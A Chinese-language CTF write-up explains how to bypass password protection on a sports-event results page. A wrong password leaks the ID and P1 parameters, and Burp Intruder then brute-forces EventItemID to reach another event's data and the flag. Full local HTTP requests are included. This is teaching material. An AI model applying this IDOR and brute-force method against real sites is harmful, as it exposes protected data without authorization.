这道题目是由我真实挖洞的经历改编的。

1.随便注册一个账号，登录

2.在赛事页面，输入“春季田径运动会”的密码（题目提供的sport2024），抓包。![1793094767106](image/README/1793094767106.png)

发现三个数据包：

![1793152576379](image/README/1793152576379.png)

![1793152595738](image/README/1793152595738.png)

![1793152633425](image/README/1793152633425.png)

3.显然第三个请求包是最终查看数据的请求包：

```
POST /LoadEventResultPublic_Jas.php HTTP/1.1
Host: 127.0.0.1.nip.io:9999
Content-Length: 61
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/155.0.0.0 Safari/537.36
Origin: http://127.0.0.1.nip.io:9999
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://127.0.0.1.nip.io:9999/CheckPSW_Reg_OL_Res_Jas.php
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Cookie: csrftoken=7BUIZLgdRP3E5yNiCdNb04o0cHnjEtIW; PHPSESSID=e813a95e63f2de664fbe89a987788568
Connection: keep-alive

ID=3090&P1=2bd84a5fdb92eaae2a19e5c46e7d1850&EventItemID=92899
```

有的同学会想到直接拿第三个请求包来越权，但只可惜这是行不通的，因为秋季篮球联赛的三个参数的值（ID、P1、EventItemID）都是未知的，显然不可能对三者同时进行爆破。因此，我们要重新研究整个流程，看看这三个参数是从哪里来的。

4.为了更好地理解整个流程，我们来研究一下输入错误的密码时的情况：

输入错误的密码，抓包：

![1793152763612](image/README/1793152763612.png)

![1793152835620](image/README/1793152835620.png)

第一个数据包和之前密码正确时的第一个数据包完全相同，所以不用看（我没法告诉你为什么，这是一种叫做直觉的东西）。第二个数据包非常有趣：

```
POST /CheckPSW_Reg_OL_Res_Jas.php HTTP/1.1
Host: 127.0.0.1.nip.io:9999
Content-Length: 94
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/155.0.0.0 Safari/537.36
Origin: http://127.0.0.1.nip.io:9999
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://127.0.0.1.nip.io:9999/index.php
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Cookie: csrftoken=7BUIZLgdRP3E5yNiCdNb04o0cHnjEtIW; PHPSESSID=e813a95e63f2de664fbe89a987788568
Connection: keep-alive

ID=3090&Key=1&P1=2bd84a5fdb92eaae2a19e5c46e7d1850&Token=d6b9bbba854529bb4c96ceaf16b67735&PWS=1
```

我们可以看到，这里出现了ID、P1参数，这正好都是我们在数据包3查看数据时要用到的，所以，我们通过输入错误的密码就可以拿到两个参数，最后只有一个EventItemID参数需要暴力破解！！！

5.在秋季篮球联赛处随便输入密码（我们不需要正确的密码），抓包：

![1793154018471](image/README/1793154018471.png)

在第二个请求包（如图所示）中顺利拿到ID和P1

6.接下来就是构造查看数据所需要的第三个请求包（拿之前春季田径运动会的第三个请求包来改是最方便的）：

把ID和P1改掉：

![1793154492225](image/README/1793154492225.png)


接下来右键菜单发送到intruder，用intruder爆破EventItemID:

![1793154573640](image/README/1793154573640.png)

payload类型设为数值，从00000到99999 开始爆破（上图）：

![1793154877612](image/README/1793154877612.png)

嗯，前面这十几条长度特别长的显然都是正确的EventItemId

![1793154834496](image/README/1793154834496.png)

在视图过滤中搜索flag

![1793154982208](image/README/1793154982208.png)

burp的页面渲染有点问题，不过请求包中可以看到flag：

![1793155068272](image/README/1793155068272.png)

也可以把请求包右键菜单发送到repeater

在repeater发送请求后，在响应包中右键菜单选择在浏览器中打开响应

![1793155155473](image/README/1793155155473.png)

同样看到flag

![1793155199089](image/README/1793155199089.png)
